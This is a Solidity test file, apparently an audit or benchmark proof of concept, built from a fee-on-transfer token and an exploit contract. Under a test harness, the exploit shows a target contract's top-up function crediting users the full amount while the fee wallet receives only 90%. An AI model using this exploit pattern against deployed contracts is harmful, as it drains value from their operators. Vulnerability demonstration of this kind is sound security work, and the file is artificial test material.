// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FeeToken_9020_L09_r2 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 amount) public {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) public returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) public returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) public returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;

        uint256 fee = amount / 10;
        balanceOf[to] += amount - fee;
        balanceOf[address(this)] += fee;

        emit Transfer(from, to, amount - fee);
        emit Transfer(from, address(this), fee);
        return true;
    }
}

contract Exploit_9020_L09_r2 is ExhibitHarness {
    function _topUp(FeeToken_9020_L09_r2 token, address attacker, uint256 amount)
        private
        returns (uint256 credited, uint256 received)
    {
        token.mint(attacker, amount);

        vm.startPrank(attacker);
        token.approve(address(blueprint), type(uint256).max);
        uint256 beforeBal = token.balanceOf(blueprint.feeCollectionWalletAddress());
        blueprint.userTopUp(address(token), amount);
        vm.stopPrank();

        credited = blueprint.userTopUpMp(attacker, address(token));
        received = token.balanceOf(blueprint.feeCollectionWalletAddress()) - beforeBal;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        FeeToken_9020_L09_r2 token1 = new FeeToken_9020_L09_r2();
        FeeToken_9020_L09_r2 token2 = new FeeToken_9020_L09_r2();

        // Admin enables the attacker-controlled payment tokens.
        blueprint.addPaymentAddress(address(token1));
        blueprint.addPaymentAddress(address(token2));

        _measureToken(address(token1));
        _measureToken(address(token2));

        address attacker1 = vm.addr(0xA11CE);
        address attacker2 = vm.addr(0xB0B);
        _attacker(attacker1);
        _attacker(attacker2);

        // Large realistic amount: full credit, only 90% delivered.
        uint256 amount1 = 1_000_000e18;
        (uint256 credited1, uint256 received1) = _topUp(token1, attacker1, amount1);
        assertEq(credited1, amount1, "full credit for large amount");
        assertEq(received1, amount1 - amount1 / 10, "fee wallet received only 90%");
        assertGt(credited1, received1, "credited exceeds funds actually collected");

        // Near-uint256-max amount with max approval: no overflow revert, same divergence.
        uint256 amount2 = type(uint256).max - 1;
        (uint256 credited2, uint256 received2) = _topUp(token2, attacker2, amount2);
        assertEq(credited2, amount2, "full credit near uint256 max");
        assertEq(received2, amount2 - amount2 / 10, "fee wallet received only 90% near max");
        assertGt(credited2, received2, "credited exceeds funds actually collected near max");

        // Core invariant of the accounting: userTopUpMp credit must equal tokens
        // actually collected by the fee wallet. It is broken in both value regimes.
        _impact("broken_invariant", 1);
        _impact("accounting_gap_1", credited1 - received1);
        _impact("accounting_gap_2", credited2 - received2);
    }
}

